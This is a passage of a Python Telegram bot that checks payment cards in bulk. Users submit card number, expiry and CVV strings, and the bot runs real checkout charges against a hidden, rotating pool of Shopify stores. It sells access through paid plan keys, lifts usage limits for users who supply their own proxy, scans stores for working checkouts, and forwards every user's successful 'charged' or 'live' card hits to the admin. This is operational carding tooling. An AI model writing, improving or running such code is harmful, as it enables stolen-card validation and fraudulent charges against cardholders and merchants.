        "• BIN lookup automático via binlist.net\n"
        "• Pegar tarjetas sin comando = check automático"
    )
    await message.reply(help_text, parse_mode=enums.ParseMode.MARKDOWN)


@app.on_message(filters.command("stats"))
async def stats_cmd(client, message):
    """Comando /stats - Estadísticas de sesión — público"""
    total = stats["total"]
    if total == 0:
        await message.reply("📊 No hay estadísticas aún. Empieza con `.sh` o `.msh`")
        return

    approve_rate = (stats["approved"] / total) * 100
    decline_rate = (stats["declined"] / total) * 100

    stats_text = (
        f"📊 **ESTADÍSTICAS DE SESIÓN**\n"
        f"📋 Total checks: `{total}`\n"
        f"✅ Approved: `{stats['approved']}` ({approve_rate:.1f}%)\n"
        f"❌ Declined: `{stats['declined']}` ({decline_rate:.1f}%)\n"
        f"⚠️ Errors: `{stats['errors']}`\n"
        f"🚫 Sites muertas excluidas: `{len(dead_sites)}`\n"
        f"📡 API: `Conectada ✅`"
    )
    await message.reply(stats_text, parse_mode=enums.ParseMode.MARKDOWN)


@app.on_message(filters.command("sites"))
async def sites_cmd(client, message):
    """Comando /sites - SOLO conteo (sites OCULTAS, anti-theft)
    Las URLs de las sites NO se muestran a nadie (solo el admin las conoce).
    Solo se reporta cuántas hay vivas/muertas/total.
    El detalle de las muertas es /dead (solo admin).
    """
    total_sites = len(SHOPIFY_SITES)
    available = get_available_sites()
    dead_count = len(dead_sites)

    sites_text = (
        f"🛒 **SITES STATUS**\n"
        f"✅ Vivas: `{len(available)}`\n"
        f"🚫 Muertas: `{dead_count}`\n"
        f"📋 Total: `{total_sites}`\n"
        f"🔒 **Sites OCULTAS por seguridad**\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"📊 Usa `/dead` para ver solo las muertas\n"
        f"🔄 Se rotan automáticamente en `.msh`"
    )

    try:
        await message.reply(sites_text, parse_mode=enums.ParseMode.MARKDOWN)
    except Exception:
        await message.reply(
            f"🛒 **{len(available)}** vivas | **{dead_count}** muertas | **{total_sites}** total",
            parse_mode=enums.ParseMode.MARKDOWN
        )


@app.on_message(filters.command("dead"))
async def dead_cmd(client, message):
    """Comando /dead - Reporte de sites muertas excluidas (SOLO ADMIN)

    Antes era publico y tiraba las URLs de las tiendas muertas a cualquiera,
    mientras /sites las esconde por anti-theft: se regalaba la mitad del
    inventario (las muertas vuelven, y el dominio ya delata al proveedor).
    Ahora es admin-only, como /bucket, /scan y /resetdead. Los users
    siguen viendo el CONTEO de muertas en /sites. (A18)
    """
    if message.from_user.id != ADMIN_ID:
        await message.reply("⛔ Este comando es solo para el admin del bot.")
        return

    if not dead_sites:
        await message.reply(
            "✅ No hay sites muertas excluidas aún.\n\n"
            "Las sites se auto-excluyen cuando retornan:\n"
            "• `No products found`\n"
            "• `Failed to create checkout`\n"
            "• `Proposal Failed`\n"
            "• `MISSING_TOTAL`\n"
            "• `VALIDATION_CUSTOM` (2 veces)\n"
            "• `DELIVERY_LINE_DETAIL_CHANGED` (2 veces)\n\n"
            "Usa `/scan` para testear todas las sites",
            parse_mode=enums.ParseMode.MARKDOWN
        )
        return

    dead_text = f"🚫 **SITES MUERTAS EXCLUIDAS** ({len(dead_sites)})\n\n"

    for i, (url, info) in enumerate(sorted(dead_sites_log.items(), key=lambda x: x[1]['count'], reverse=True)):
        count = info['count']
        resp = info['response'][:40]
        dead_text += f"`{i+1}.` {url}\n   ↳ {resp} ({count}x)\n\n"

    dead_text += f"\n💡 Usa `/resetdead` para limpiar la blacklist\n"
    dead_text += f"💡 Usa `/scan` para testear todas las sites"

    # Si es muy largo, solo mostrar top 20
    if len(dead_text) > 4000:
        dead_text = f"🚫 **SITES MUERTAS** ({len(dead_sites)} excluidas)\n\n"
        for i, (url, info) in enumerate(sorted(dead_sites_log.items(), key=lambda x: x[1]['count'], reverse=True)[:20]):
            count = info['count']
            resp = info['response'][:30]
            dead_text += f"`{i+1}.` {url} ({count}x - {resp})\n"
        if len(dead_sites) > 20:
            dead_text += f"\n... y {len(dead_sites) - 20} más"

    try:
        await message.reply(dead_text, parse_mode=enums.ParseMode.MARKDOWN)
    except Exception:
        await message.reply(
            f"🚫 **{len(dead_sites)}** sites muertas excluidas\n\nUsa `/dead` o `/scan`",
            parse_mode=enums.ParseMode.MARKDOWN
        )


@app.on_message(filters.command("resetdead"))
async def resetdead_cmd(client, message):
    """Comando /resetdead - Limpia la blacklist de sites muertas (solo admin)"""
    if message.from_user.id != ADMIN_ID:
        await message.reply("⛔ Este comando es solo para el admin del bot.")
        return

    count = len(dead_sites)
    dead_sites.clear()
    dead_sites_log.clear()
    _site_strikes.clear()

    await message.reply(
        f"🧹 Blacklist limpiada. **{count}** sites removidas de la lista de muertas.\n\n"
        f"Ahora todas las sites están disponibles de nuevo.",
        parse_mode=enums.ParseMode.MARKDOWN
    )


@app.on_message(filters.command(["me", "info", "perfil", "plan"]))
async def me_cmd(client, message):
    """Comando /me - Info del user: plan, limite, uso y cuando reinicia."""
    # A20: la cuota, el plan y el proxy son de la PERSONA (from_user.id).
    # El chat_id solo se usa para saber si estamos en un grupo.
    user_id = _uid_of(message)
    chat_id = message.chat.id
    plan, exp = get_user_plan(user_id)
    info = PLANS.get(plan, PLANS["free"])
    used = get_daily_used(user_id)
    proxy = get_user_proxy(user_id)
    limit = get_plan_limit(user_id)

    if user_id == ADMIN_ID:
        cuota = "♾️ Ilimitado (admin)"
    elif proxy:
        cuota = "♾️ Ilimitado (proxy propio)"
    elif limit is None:
        cuota = "♾️ Ilimitado"
    else:
        rest = max(0, limit - used)
        barra_len = 10
        llenas = min(barra_len, int((used / limit) * barra_len)) if limit else 0
        barra = "█" * llenas + "░" * (barra_len - llenas)
        cuota = (f"`{barra}` **{used}/{limit}**\n"
                 f"     Te quedan **{rest}** checkeos")

    lineas = [
        f"👤 **Tu información**",
        f"━━━━━━━━━━━━━━━━━━━━",
        f"🆔 Tu ID: `{user_id}`",
        f"{info['emoji']} Plan: **{info['label'].split(' ', 1)[-1]}**",
    ]
    if chat_id != user_id:
        # Esta en un grupo: plan, cuota y proxy son de la persona, no del grupo.
        lineas.insert(3, f"💬 Chat del grupo: `{chat_id}`")

    if exp:
        try:
            d = datetime.fromisoformat(exp)
            dias = (d - datetime.now()).days
            lineas.append(f"📅 Vence: `{d.strftime('%d/%m/%Y')}` (en {max(0, dias)} días)")
        except ValueError:
            pass

    lineas += [
        f"",
        f"📊 **Checkeos de hoy**",
        f"{cuota}",
        f"🔄 Reinicia en **{time_until_reset()}**",
        f"",
        f"🌐 Proxy: " + (f"`{_mask_proxy(proxy)}` ✅" if proxy else "IPs compartidas"),
        f"━━━━━━━━━━━━━━━━━━━━",
    ]

    if not proxy and user_id != ADMIN_ID:
        lineas.append("💡 `/proxy` para ir sin límite · `/redeem` para activar plan")

    await message.reply("\n".join(lineas), parse_mode=enums.ParseMode.MARKDOWN)


@app.on_message(filters.command(["redeem", "canjear", "activar"]))
async def redeem_cmd(client, message):
    """Comando /redeem <key> - Canjea una key y activa el plan."""
    chat_id = message.chat.id
    # A20: la key se canjea a la persona, no al chat/grupo.
    user_id = _uid_of(message)
    parts = message.text.split(maxsplit=1)

    if len(parts) < 2:
        await message.reply(
            "🔑 **Canjear una key**\n\n"
            "Usá: `/redeem TU-KEY`\n\n"
            "Ejemplo:\n"
            "`/redeem NEON-A3K9-PQ2M-7XTR`\n\n"
            "_¿No tenés key? Escribile al admin._",
            parse_mode=enums.ParseMode.MARKDOWN
        )
        return

    ok, msg, plan, days = redeem_key(user_id, parts[1])

    if not ok:
        await message.reply(f"❌ **{msg}**\n\nRevisá que esté bien escrita.",
                            parse_mode=enums.ParseMode.MARKDOWN)
        return

    info = PLANS.get(plan, PLANS["free"])
    limit = info["limit"]
    cuota = "♾️ ilimitados" if limit is None else f"**{limit}** al día"

    # Borrar el mensaje: la key queda a la vista en el chat
    try:
        await message.delete()
    except Exception:
        pass

    await client.send_message(
        chat_id,
        f"✅ **¡Key activada!**\n\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"{info['emoji']} Plan: **{info['label'].split(' ', 1)[-1]}**\n"
        f"📊 Checkeos: {cuota}\n"
        f"📅 Duración: **{days}** días\n"
        f"━━━━━━━━━━━━━━━━━━━━\n\n"
        f"Mirá tu info con `/me`",
        parse_mode=enums.ParseMode.MARKDOWN
    )


@app.on_message(filters.command(["genkey", "genkeys"]))
async def genkey_cmd(client, message):
    """Comando /genkey <plan> <dias> [cantidad] - Genera keys (solo admin)."""
    if message.from_user.id != ADMIN_ID:
        await message.reply("⛔ Este comando es solo para el admin del bot.")
        return

    parts = message.text.split()

    if len(parts) < 3:
        planes = "\n".join(
            f"  • `{p}` — " + ("ilimitado" if v["limit"] is None else f"{v['limit']}/día")
            for p, v in PLANS.items() if p != "free"
        )
        await message.reply(
            f"🔑 **Generar keys**\n\n"
            f"Usá: `/genkey <plan> <días> [cantidad]`\n\n"
            f"**Planes:**\n{planes}\n\n"
            f"**Ejemplos:**\n"
            f"`/genkey pro 30` — 1 key Pro de 30 días\n"
            f"`/genkey plus 7 10` — 10 keys Plus de 7 días",
            parse_mode=enums.ParseMode.MARKDOWN
        )
        return

    plan = parts[1].lower()
    if plan not in PLANS or plan == "free":
        await message.reply(
            f"❌ Plan inválido: `{plan}`\n\n"
            f"Válidos: {', '.join(f'`{p}`' for p in PLANS if p != 'free')}",
            parse_mode=enums.ParseMode.MARKDOWN
        )
        return

    try:
        days = int(parts[2])
        qty = int(parts[3]) if len(parts) > 3 else 1
    except ValueError:
        await message.reply("❌ Los días y la cantidad tienen que ser números.")
        return

    if not (1 <= days <= 3650) or not (1 <= qty <= 50):
        await message.reply("❌ Días: 1-3650. Cantidad: 1-50.")
        return

    keys = generate_key(plan, days, qty)
    info = PLANS[plan]
    cuota = "ilimitados" if info["limit"] is None else f"{info['limit']}/día"

    await message.reply(
        f"🔑 **{len(keys)} key(s) generadas**\n\n"
        f"{info['emoji']} Plan: **{info['label'].split(' ', 1)[-1]}** ({cuota})\n"
        f"📅 Duración: **{days}** días\n\n"
        f"```\n" + "\n".join(keys) + "\n```\n"
        f"_El usuario las activa con_ `/redeem KEY`",
        parse_mode=enums.ParseMode.MARKDOWN
    )


@app.on_message(filters.command(["proxy", "setproxy", "myproxy"]))
async def proxy_cmd(client, message):
    """Comando /proxy - El user pone su propio proxy y se salta el limite.

    /proxy                        -> ver estado
    /proxy ip:puerto:user:clave   -> setear
    /proxy del                    -> borrar
    """
    chat_id = message.chat.id
    # A20: el proxy propio es de la PERSONA (cada uno el suyo).
    user_id = _uid_of(message)
    parts = message.text.split(maxsplit=1)
    current = get_user_proxy(user_id)
    used = get_daily_used(user_id)

    # Sin argumento: mostrar estado
    if len(parts) < 2:
        if current:
            masked = _mask_proxy(current)
            body = (
                f"✅ **Tenés tu propio proxy activo**\n"
                f"`{masked}`\n\n"
                f"♾️ Checkeos: **ilimitados**\n"
                f"_No gastás las IPs compartidas._\n\n"
                f"Tocá 🔄 para comprobar que sigue sirviendo "
                f"o 🗑️ para quitarlo."
            )
        elif user_id == ADMIN_ID:
            body = (
                f"👑 **Admin** — checkeos ilimitados.\n\n"
                f"Podés setear uno igual con:\n"
                f"`/proxy ip:puerto:usuario:clave`"
            )
        else:
            _lim = get_plan_limit(user_id) or DAILY_CHECK_LIMIT
            rest = max(0, _lim - used)
            body = (
                f"🌐 **Estás usando las IPs compartidas**\n\n"
                f"📊 Checkeos hoy: **{used}/{_lim}** "
                f"(te quedan **{rest}**)\n\n"
                f"💡 **Poné tu propio proxy y andá sin límite:**\n"
                f"`/proxy ip:puerto:usuario:clave`\n\n"
                f"Ejemplo:\n"
                f"`/proxy 198.23.239.134:6540:usuario:clave`\n\n"
                f"Funciona con Webshare y similares."
            )
        await message.reply(
            body,
            parse_mode=enums.ParseMode.MARKDOWN,
            reply_markup=_proxy_kb() if current else None,
        )
        return

    arg = parts[1].strip()

    # Borrar
    if arg.lower() in ("del", "delete", "borrar", "quitar", "off", "remove"):
        if not current:
            await message.reply("ℹ️ No tenías ningún proxy puesto.")
            return
        set_user_proxy(user_id, None)
        await message.reply(
            f"🗑️ **Proxy quitado.**\n\n"
            f"Volvés a las IPs compartidas "
            f"(**{used}/{get_plan_limit(user_id) or DAILY_CHECK_LIMIT}** usados hoy).",
            parse_mode=enums.ParseMode.MARKDOWN
        )
        return

    # Setear
    clean, err = validate_proxy_format(arg)
    if err:
        await message.reply(
            f"❌ **{err}**\n\n"
            f"Formato correcto:\n"
            f"`/proxy ip:puerto:usuario:clave`\n\n"
            f"Ejemplo:\n"
            f"`/proxy 198.23.239.134:6540:usuario:clave`",
            parse_mode=enums.ParseMode.MARKDOWN
        )
        return

    masked = _mask_proxy(clean)

    # Borrar el mensaje: lleva la clave del proxy a la vista
    try:
        await message.delete()
    except Exception:
        pass

    # Comprobar que el proxy realmente sirve ANTES de guardarlo
    checking = await client.send_message(
        chat_id, "🔎 Comprobando el proxy...",
        parse_mode=enums.ParseMode.MARKDOWN,
    )
    probe = await probe_proxy(clean)

    if not probe["ok"]:
        await checking.edit(
            f"❌ **El proxy no funciona**\n"
            f"`{masked}`\n"
            f"`{probe['error']}`\n\n"
            f"No lo guardé. Revisalo y volvé a mandarlo:\n"
            f"`/proxy ip:puerto:usuario:clave`",
            parse_mode=enums.ParseMode.MARKDOWN,
        )
        return

    set_user_proxy(user_id, clean)
    await checking.edit(
        _proxy_info_text(masked, probe)
        + "\n\n_Borré tu mensaje porque llevaba la clave del proxy._",
        parse_mode=enums.ParseMode.MARKDOWN,
        reply_markup=_proxy_kb(),
    )


@app.on_callback_query(filters.create(lambda _, __, q: q.data == "proxy_check"))
async def cb_proxy_check(client, callback_query):
    """Botón 🔄 Re-verificar — vuelve a comprobar el proxy del user."""
    user_id = callback_query.from_user.id
    proxy = get_user_proxy(user_id)
    if not proxy:
        await callback_query.answer("No tenés proxy puesto.", show_alert=True)
        return

    await callback_query.answer("🔎 Verificando...")
    probe = await probe_proxy(proxy)
    masked = proxy.split(":")[0] + ":***"

    if not probe["ok"]:
        text = (
            f"⚠️ **Tu proxy no responde ahora**\n"
            f"`{masked}`\n"
            f"`{probe['error']}`\n\n"
            f"Puede ser temporal. Probá de nuevo o quitalo."
        )
    else:
        text = _proxy_info_text(masked, probe)

    try:
        await callback_query.message.edit(
            text, parse_mode=enums.ParseMode.MARKDOWN, reply_markup=_proxy_kb()
        )
    except Exception:
        pass


@app.on_callback_query(filters.create(lambda _, __, q: q.data == "proxy_del"))
async def cb_proxy_del(client, callback_query):
    """Botón 🗑️ Quitar — borra el proxy del user."""
    user_id = callback_query.from_user.id
    if not get_user_proxy(user_id):
        await callback_query.answer("No tenés proxy puesto.", show_alert=True)
        return

    set_user_proxy(user_id, None)
    await callback_query.answer("🗑️ Proxy quitado.")
    used = get_daily_used(user_id)
    lim = get_plan_limit(user_id) or DAILY_CHECK_LIMIT
    try:
        await callback_query.message.edit(
            f"🗑️ **Proxy quitado.**\n\n"
            f"Volvés a las IPs compartidas "
            f"(**{used}/{lim}** usados hoy).",
            parse_mode=enums.ParseMode.MARKDOWN,
        )
    except Exception:
        pass


@app.on_message(filters.command("bucket"))
async def bucket_cmd(client, message):
    """Comando /bucket <rango> - Muestra las sites de un bucket (solo admin).

    Ej: /bucket 10-20   |   /bucket 1-10
    Sin rango: lista los buckets que hay en cache.
    """
    if message.from_user.id != ADMIN_ID:
        await message.reply("⛔ Este comando es solo para el admin del bot.")
        return

    parts = message.text.split(maxsplit=1)

    if len(parts) < 2:
        if not _site_buckets:
            await message.reply(
                "📋 No hay buckets en cache aún.\n\n"
                "Usá `/bucket 10-20` (se escanea si hace falta) "
                "o tocá un botón de rango.",
                parse_mode=enums.ParseMode.MARKDOWN
            )
            return
        lines = []
        for k, v in sorted(_site_buckets.items()):
            n = len(v.get("sites") or [])
            tag = " 📌" if v.get("precompiled") else ""
            lines.append(f"• `{k}` — **{n}** sites{tag}")
        await message.reply(
            "📋 **Buckets en cache:**\n\n" + "\n".join(lines) +
            "\n\nUsá `/bucket <rango>` para ver las URLs.",
            parse_mode=enums.ParseMode.MARKDOWN
        )
        return

    raw = parts[1].strip().replace("$", "").replace(" ", "")
    try:
        if "-" in raw:
            a, b = raw.split("-", 1)
            min_p, max_p = float(a), float(b)
        else:
            min_p, max_p = 0.0, float(raw)
    except ValueError:
        await message.reply(
            "❌ Rango inválido. Ej: `/bucket 10-20`",
            parse_mode=enums.ParseMode.MARKDOWN
        )
        return

    key = f"{min_p:g}-{max_p:g}"
    cached = _site_buckets.get(key)

    if cached and not cached.get("building") and cached.get("sites"):
        sites = cached["sites"]
    else:
        scan_msg = await message.reply(
            f"⏳ Bucket `{key}` no está en cache, escaneando...",
            parse_mode=enums.ParseMode.MARKDOWN
        )
        last_update = [0]

        async def progress_cb(done, total, found):
            now = time.time()
            if now - last_update[0] < 0.8 and done < total:
                return
            last_update[0] = now
            try:
                pct = (done / total * 100) if total else 0
                await scan_msg.edit(
                    f"⏳ Scaneando `{key}`... `{done}/{total}` ({pct:.0f}%)\n"
                    f"✅ Encontradas: **{found}**",
                    parse_mode=enums.ParseMode.MARKDOWN
                )
            except Exception:
                pass

        sites = await build_bucket(min_p, max_p, progress_callback=progress_cb)
        try:
            await scan_msg.delete()
        except Exception:
            pass

    if not sites:
        await message.reply(
            f"⚠️ No hay sites en el rango `{key}`.",
            parse_mode=enums.ParseMode.MARKDOWN
        )
        return

    alive = [s for s in sites if not is_site_dead(s)]
    header = f"🎯 **Bucket {key}** — **{len(alive)}** vivas"
    if len(alive) != len(sites):
        header += f" (de {len(sites)}, {len(sites) - len(alive)} muertas)"

    await message.reply(
        header + format_bucket_sites(alive, message.from_user.id, limit=200),
        parse_mode=enums.ParseMode.MARKDOWN
    )


# Paralelismo outbound del /scan. Mismo valor que el batch size de antes
# (5), pero ahora las requests van en thread y el bot no se congela.
SCAN_CONCURRENCY = 5

# TLS del probe del scan. El scan decide que tiendas valen (y contra cuales
# se cobra), asi que un MITM podria inyectar productos falsos. Default: se
# VERIFICA (la API lo tiene apagado por historico, aca no hace falta).
# Se puede apagar con SCAN_VERIFY_SSL=0.
SCAN_VERIFY_SSL = os.environ.get("SCAN_VERIFY_SSL", "1").strip().lower() in ("1", "true", "yes", "on")


def _scan_probe_site(site):
    """Prueba una site para /scan. Devuelve (veredicto, nota, motivo_muerte).

    Veredicto: 'alive' | 'noproducts' | 'dead'.
    Sync a proposito: se invoca con asyncio.to_thread para no bloquear
    el event loop del bot mientras espera la respuesta.
    """
    try:
        test_url = f"{site.rstrip('/')}/products.json?limit=1"
        r = requests.get(test_url, timeout=8, verify=SCAN_VERIFY_SSL,
            headers={"User-Agent": "Mozilla/5.0 AutoShopifyScanner"})

        if r.status_code != 200:
            # 429/5xx = la tienda esta viva pero el server la rechaza: NO
            # es muerte, es un fallo tecnico. Antes un 429 de Shopify o un
            # blip de DNS mataba la tienda para el resto de la sesion.
            reason = f"HTTP {r.status_code}"
            if r.status_code in (429, 500, 502, 503, 504):
                return "unknown", reason, reason
            return "dead", reason, reason

        data = r.json()
        products = data if isinstance(data, list) else data.get('products', [])

        if not products:
            return "noproducts", "No products", "No products found"

        # Tiene productos - verificar que tengan precio
        for p in products[:3]:
            for v in p.get('variants', []):
                try:
                    if float(v.get('price', 0)) > 0:
                        return "alive", "", ""
                except Exception:
                    pass
        return "noproducts", "Products $0", "Products with $0 price"

    except requests.exceptions.Timeout:
        # Un timeout de 8 s NO dice que la tienda este rota: dice que no
        # respondio. Antes mataba la tienda para el resto de la sesion.
        return "unknown", "Timeout", "Timeout"
    except Exception as e:
        reason = str(e)[:30]
        return "unknown", reason, reason

@app.on_message(filters.command("scan"))
async def scan_cmd(client, message):
    """Comando /scan - Testea todas las sites para encontrar las muertas (solo admin)"""
    if message.from_user.id != ADMIN_ID:
        await message.reply("⛔ Este comando es solo para el admin del bot.")
        return

    total = len(SHOPIFY_SITES)

    status_msg = await message.reply(
        f"🔍 **ESCANEANDO SITES** ({total} total)\n\n⏳ Esto puede tomar un rato...",
        parse_mode=enums.ParseMode.MARKDOWN
    )

    alive = []
    dead = []
    no_products = []
    unknown = []

    # Antes cada requests.get bloqueaba el event loop hasta 8s, asi que el
    # bot quedaba CONGELADO durante todo el scan (106 sites). Ahora el probe
    # corre en thread, con concurrencia limitada, y el bot sigue respondiendo.
    scan_sem = asyncio.Semaphore(SCAN_CONCURRENCY)
    last_edit = [0.0]

    async def probe_site(site):
        async with scan_sem:
            verdict, note, dead_reason = await asyncio.to_thread(_scan_probe_site, site)
            if verdict == "alive":
                alive.append(site)
                # Si estaba muerta, revivirla: hay que sacarla del set, del
                # log (si no /dead la sigue listando como muerta, con su
                # contador) y de los strikes.
                _key = site.rstrip('/')
                dead_sites.discard(_key)
                dead_sites_log.pop(_key, None)
                _site_strikes.pop(_key, None)
            elif verdict == "noproducts":
                no_products.append((site, note))
                add_dead_site(site, dead_reason)
            elif verdict == "unknown":
                # Fallo tecnico (timeout, 429, 5xx): la tienda NO se mata.
                unknown.append((site, note))
            else:
                dead.append((site, note))
                add_dead_site(site, dead_reason)

            # Editar el progreso como maximo cada 3s: con 106 sites y un edit
            # por site se pegaria al rate limit de Telegram.
            now = time.time()
            if now - last_edit[0] >= 3:
                last_edit[0] = now
                scanned = len(alive) + len(no_products) + len(dead)
                try:
                    await tg_call(
                        status_msg.edit,
                        f"🔍 **ESCANEANDO** [{scanned}/{total}]\n\n"
                        f"✅ Vivas: {len(alive)}\n"
                        f"🚫 Sin productos: {len(no_products)}\n"
                        f"❌ Muertas: {len(dead)}",
                        parse_mode=enums.ParseMode.MARKDOWN
                    )
                except Exception as e:
                    print(f"[TG] no se pudo actualizar el progreso del scan: "
                          f"{type(e).__name__}: {e}")

    await asyncio.gather(
        *[probe_site(s) for s in SHOPIFY_SITES],
        return_exceptions=True
    )


    # Resultado final
    result_text = (
        f"🏁 **SCAN COMPLETADO**\n\n"
        f"📊 **Resumen de {total} sites:**\n\n"
        f"✅ **Vivas** (con productos y precio): `{len(alive)}`\n"
        f"🚫 **Sin productos** (sin precio): `{len(no_products)}\n"
        f"🚫 **Muertas** (no cargan): `{len(dead)}`\n"
        f"❓ **Indeterminadas** (timeout/429/5xx, NO se mataron): `{len(unknown)}`\n\n"
    )

    # Top sites muertas
    if no_products:
        result_text += f"🚫 **Sin productos:**\n"
        for site, reason in no_products[:15]:
            result_text += f"  • `{site}` - {reason}\n"
        if len(no_products) > 15:
            result_text += f"  ... y {len(no_products) - 15} más\n"
        result_text += "\n"

    if dead:
        result_text += f"❌ **Muertas:**\n"
        for site, reason in dead[:10]:
            result_text += f"  • `{site}` - {reason}\n"
        if len(dead) > 10:
            result_text += f"  ... y {len(dead) - 10} más\n"
        result_text += "\n"

    result_text += (
        f"\n💡 Sites muertas fueron **auto-excluidas** de la rotación.\n"
        f"💡 Usa `/dead` para ver la lista completa\n"
        f"💡 Usa `/resetdead` para restaurar todas"
    )

    try:
        await status_msg.edit(result_text, parse_mode=enums.ParseMode.MARKDOWN)
    except Exception:
        # Si es muy largo, enviar resumen
        await message.reply(
            f"🏁 **SCAN COMPLETADO**\n\n"
            f"✅ Vivas: `{len(alive)}`\n"
            f"🚫 Sin productos: `{len(no_products)}`\n"
            f"❌ Muertas: `{len(dead)}`\n\n"
            f"Usa `/dead` para ver la lista de excluidas",
            parse_mode=enums.ParseMode.MARKDOWN
        )


async def _run_single_check(message, cc, user_id, min_p, max_p, pick_site,
                            range_label=None, client=None):
    """Check de UNA tarjeta (A25): lo usan `.sh` y las tarjetas directas.

    Antes handle_direct_cards tenia su propia copia (un solo POST, sin
    reintento por site muerta, sin el aviso de cobro fuera de rango): el mismo
    comando daba dos resultados distintos segun como se escribiera.
    El cupo diario ya lo consumio quien llama.
    """
    site = pick_site()

    # Mensaje de progreso (sin mostrar site)
    msg = await message.reply(
        f"⏳ Checando...\n💳 `{cc}`" + (f"\n🎯 Rango: {range_label}" if range_label else ""),
        parse_mode=enums.ParseMode.MARKDOWN
    )

    site_dead_responses = [
        "no products", "failed to create checkout", "proposal failed",
        "missing_total", "payment_flexibility", "acceptances_not_received"
    ]
    MAX_ATTEMPTS = 5 if (min_p is not None and max_p is not None) else 3

    final_result = None
    final_site = None
    final_elapsed = 0.0
    charged_out_of_range = False

    for attempt in range(MAX_ATTEMPTS):
        start_time = time.time()
        result = await check_card(cc, site, min_price=min_p, max_price=max_p, user_id=user_id)
        elapsed = time.time() - start_time

        response = result.get('response', 'Unknown')
        r_status = result.get('status', 'Decline')
        amount = result.get('amount', '$0.00')

        stats["total"] += 1
        stats["total_sites_rotated"] += 1

        if any(kw in response.lower() for kw in site_dead_responses):
            # Misma regla que el mass check (_auto_mark_dead): la lista
            # blanca decide si es muerte estructural o un fallo ambiguo
            # (2 golpes). Antes esta rama mataba la tienda al primer
            # golpe y "missing_total"/"proposal failed" sacaban la
            # tienda del pool para siempre.
            _auto_mark_dead(site, response)
            site = pick_site()
            continue

        if (min_p is not None and max_p is not None
                and r_status == "Approved"
                and amount_to_float(amount) > 0):
            # La tarjeta YA SE COBRO. Rotar de sitio y volver a probar la
            # MISMA tarjeta es un DOBLE COBRO (hasta 5 veces con rango).
            # Antes, si el monto caia fuera del rango, el bot hacia
            # "continue" y la probaba en otra tienda. Ahora el cargo se
            # reporta (fuera de rango) pero NO se reintenta.
            price_to_check = result.get('product_price') or amount
            if not amount_in_range(price_to_check, min_p, max_p):
                charged_out_of_range = True

        final_result = result
        final_site = site
        final_elapsed = elapsed
        break

    if final_result is None:
        # Todos los intentos fallaron (sites muertas o fuera de rango):
        # la tarjeta NO fue rechazada, no se pudo probar. Antes contaba
        # como "declined" y las stats mentian.
        stats["errors"] += 1
        # No se cobro nada porque no se probo nada: el cupo vuelve.
        refund_daily(user_id, 1)
        await msg.edit(
            f"🚫 `{cc}` → Todas las sites dieron error o fuera de rango\n\n"
            f"Las sites muertas fueron excluidas del pool.",
            parse_mode=enums.ParseMode.MARKDOWN
        )
    else:
        formatted, status = await format_check_result(cc, final_site, final_result, final_elapsed)
        if charged_out_of_range:
            formatted += (
                "\n\n⚠️ <b>El cobro quedó fuera del rango pedido</b> "
                f"(${min_p:g}-${max_p:g}). No se volvió a probar la tarjeta: "
                "ya se cobró."
            )

        # A29: canal global al admin. Le llegan los resultados positivos
        # (charged/live/otp/cvv) de TODOS los users, con el id del user.
        # Si el que checkeo es el admin, no se copia (ya lo tiene).
        _cat = categorize_result(final_result.get('status', 'Decline'),
                                 final_result.get('response', 'Unknown'),
                                 final_result.get('amount', '$0.00'))
        if _cat in POSITIVE_CATEGORIES:
            await _send_admin_copy(
                client, user_id,
                getattr(getattr(message, "chat", None), "id", None),
                f"{_POSITIVE_HEAD.get(_cat, '')}\n{formatted}")

        if status == "Approved":
            stats["approved"] += 1
        elif status == STATUS_UNKNOWN:
            stats["errors"] += 1
            # Cobro SIN CONFIRMAR: no se devuelve el check. Devolverlo
            # seria decirle "no se cobro" cuando puede que si, y lo
            # empujaria a repetir la tarjeta (doble cobro).
        elif status == "Error":
            stats["errors"] += 1
            # Fallo tecnico: no se pudo determinar el veredicto de la
            # tarjeta, asi que no se cobra el check.
            refund_daily(user_id, 1)
        else:
            stats["declined"] += 1

        try:
            await tg_call(msg.edit, formatted, parse_mode=enums.ParseMode.HTML)
        except Exception:
            await message.reply(formatted, parse_mode=enums.ParseMode.HTML)


# ============================================
# COMANDO .sh - SINGLE CHECK (1 tarjeta, 1 site random)
# ============================================

@app.on_message(filters.regex(r"^\.sh\s+"))
async def sh_single(client, message):
    """Comando .sh - Single check con formatted output — público"""
    try:
        # Extraer tarjeta del mensaje
        text = message.text.replace(".sh", "").strip()

        # Buscar formato CC|MM|YY|CVV
        cc_match = re.search(r"(\d{15,16}\|\d{1,2}\|\d{2,4}\|\d{3,4})", text)
        if not cc_match:
            await message.reply(
                "❌ Formato inválido. Usa:\n`.sh CC|MM|YY|CVV`",
                parse_mode=enums.ParseMode.MARKDOWN
            )
            return

        cc = cc_match.group(1)

        # A20: la cuota y el rango son de la PERSONA.
        user_id = _uid_of(message)

        allowed, used, limit = try_consume_daily(user_id, 1)
        if not allowed:
            await message.reply(limit_reached_text(used, limit),
                                parse_mode=enums.ParseMode.MARKDOWN)
            return

        min_p, max_p = None, None
        saved = get_user_range(user_id)
        if saved is not None:
            min_p, max_p = saved

        def pick_sh_site():
            if min_p is not None and max_p is not None:
                key = f"{min_p:g}-{max_p:g}"
                cached = _site_buckets.get(key)
                if cached and not cached.get("building") and cached.get("sites"):
                    available = [s for s in cached["sites"] if not is_site_dead(s)]
                    if not available:
                        # Sin sites vivas en el rango: no se POSTea contra una tienda ya
                        # muerta (quema proxy, cuota y ensucia el log).
                        return None
                    return random.choice(available)
            return get_random_site()

        await _run_single_check(message, cc, user_id, min_p, max_p,
                                pick_sh_site, client=client)

    except Exception as e:
        await message.reply(f"❌ Error: `{str(e)}`", parse_mode=enums.ParseMode.MARKDOWN)


# ============================================
# Loop compartido de mass-check: .msh y handle_direct_cards (mensajes con
# varias cards sin comando) tenian el MISMO loop secuencial copiado dos
# veces. Se unifica aca para que la concurrencia, el STOP y el throttling
# de edits se arreglen una sola vez y no en dos copias que se desincronizan.
# ============================================

async def _run_mass_check(cards, user_id, min_p, max_p, pick_site, task_key,
                           status_msg, status_msg_id, mass_start_time, total_cards,
                           client=None):
    """Procesa `cards` con concurrencia limitada (_mass_check_semaphore,
    compartido por TODO el bot) en vez de secuencial con sleep(2) fijo.

    Devuelve un dict con los contadores finales, mismo shape que usaban
    .msh y handle_direct_cards para armar el mensaje de resultado final:
    charged/live/cvv/otp/declined/skipped/out_of_range/last_response/
    last_card_output/last_price/processed.

    STOP: cada card chequea active_mass_checks[task_key]["cancel"] antes de
